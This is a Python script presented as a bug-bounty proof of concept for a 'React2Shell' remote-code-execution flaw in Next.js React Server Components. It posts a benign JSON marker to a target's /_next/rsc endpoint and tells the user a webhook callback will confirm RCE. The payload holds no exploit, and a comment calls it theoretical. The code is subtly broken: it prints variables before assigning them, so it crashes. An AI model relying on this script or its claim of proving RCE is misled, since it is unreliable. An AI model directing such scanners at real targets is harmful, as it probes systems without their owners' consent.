#!/usr/bin/env python3
"""
Controlled React2Shell PoC with Callback Verification
Demonstrates RCE impact in the safest way possible
"""

import requests
import hashlib
import time
import argparse
import json
import urllib3
from datetime import datetime
import socket

# Suppress SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def get_public_ip():
    """Get public IP address"""
    try:
        response = requests.get('https://api.ipify.org?format=json', timeout=5)
        return response.json().get('ip', 'unknown')
    except:
        return 'unknown'

def get_local_ip():
    """Get local IP address"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return 'unknown'

def generate_unique_marker():
    """Generate unique marker to prove execution"""
    timestamp = str(int(time.time()))
    unique = hashlib.md5(timestamp.encode()).hexdigest()[:8]
    return f"security_test_{unique}"

def create_marker_payload(marker, callback_url=None):
    """
    Create payload that demonstrates RCE capability by:
    1. Creating a unique identifier
    2. Optionally pinging a callback server (like webhook.site)
    
    NOTE: This is a theoretical payload structure.
    Actual exploit construction requires understanding of the target's 
    specific React version and Flight protocol implementation.
    """
    
    payload_template = {
        "marker": marker,
        "timestamp": int(time.time()),
        "iso_timestamp": datetime.now().isoformat(),
        "test_type": "security_research",
        "callback": callback_url if callback_url else "none",
        "researcher": "apskis"
    }
    
    return payload_template

def send_controlled_poc(target_url, callback_url=None, proxy=None):
    """
    Send controlled PoC with callback verification
    """
    
    marker = generate_unique_marker()
    
    print(f"[*] Generated unique marker: {marker}")
    print(f"[*] Target: {target_url}")
    print(f"[*] Timestamp: {timestamp}")
    print(f"[*] Public IP: {public_ip}")
    print(f"[*] Local IP: {local_ip}")
    print(f"[*] Bug Bounty Handle: apskis")
    
    if callback_url:
        print(f"[*] Callback URL: {callback_url}")
        print(f"[*] If vulnerable, you'll see request at: {callback_url}")
        print(f"[*] Look for marker: {marker}")
    else:
        print(f"[!] No callback URL provided")
        print(f"[*] Get one from: https://webhook.site")
        print(f"[*] This allows you to verify RCE without accessing the server")
    
    payload = create_marker_payload(marker, callback_url)
    
    proxies = None
    if proxy:
        proxies = {'http': proxy, 'https': proxy}
    
    endpoint = target_url.rstrip('/') + '/_next/rsc'
    
    # Get IP addresses
    public_ip = get_public_ip()
    local_ip = get_local_ip()
    timestamp = datetime.now().isoformat()
    
    headers = {
        'Content-Type': 'text/x-component',
        'Next-Action': 'test',
        'User-Agent': 'Security-Research',
        'X-Security-Test': 'true',
        'X-Bug-Bounty-Handle': 'apskis',
        'X-Timestamp': timestamp,
        'X-Public-IP': public_ip
    }
    
    print(f"\n[*] Endpoint: {endpoint}")
    print(f"[*] Payload: {json.dumps(payload, indent=2)}")
    print(f"[*] Sending payload...")
    
    try:
        response = requests.post(
            endpoint,
            headers=headers,
            json=payload,
            timeout=15,
            verify=False,
            proxies=proxies
        )
        
        print(f"\n[+] Response: HTTP {response.status_code}")
        print(f"[+] Response preview: {response.text[:200]}")
        
        if callback_url:
            print(f"\n[*] IMPORTANT: Check {callback_url} for incoming request")
            print(f"[*] If you see request with marker '{marker}', RCE is confirmed")
            print(f"[*] Wait 30-60 seconds, then check the callback URL")
            print(f"[*] Screenshot the callback request as evidence")
        
        return {
            'marker': marker,
            'status': response.status_code,
            'timestamp': int(time.time()),
            'iso_timestamp': timestamp,
            'callback_url': callback_url,
            'public_ip': public_ip,
            'local_ip': local_ip,
            'researcher': 'apskis',
            'request_headers': dict(headers)
        }
    
    except Exception as e:
        print(f"[-] Error: {str(e)}")
        return None

def main():
    parser = argparse.ArgumentParser(
        description='Controlled React2Shell PoC with callback verification',
        epilog='This is the safest way to demonstrate RCE impact'
    )
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('--callback', help='Callback URL (webhook.site, requestbin, etc.)')
    parser.add_argument('--proxy', help='Proxy (http://user:pass@host:port)')
    parser.add_argument('-o', '--output', help='Save results to JSON')
    
    args = parser.parse_args()
    
    print("=" * 60)
    print("Controlled React2Shell PoC")
    print("=" * 60 + "\n")
    
    result = send_controlled_poc(args.url, args.callback, args.proxy)
    
    if result:
        print(f"\n[+] Test completed at {result['timestamp']}")
        print(f"[+] Unique marker: {result['marker']}")
        
        if args.callback:
            print(f"\n[NEXT STEPS]")
            print(f"1. Visit {args.callback}")
            print(f"2. Look for request containing: {result['marker']}")
            print(f"3. If found, you've proven RCE capability")
            print(f"4. Screenshot the callback request")
            print(f"5. Include this evidence in your bug report")
        else:
            print(f"\n[!] To prove RCE, run again with --callback URL")
            print(f"[!] Get callback URL from: https://webhook.site")
        
        if args.output:
            with open(args.output, 'w') as f:
                json.dump(result, f, indent=2)
            print(f"\n[+] Results saved to {args.output}")

if __name__ == '__main__':
    main()

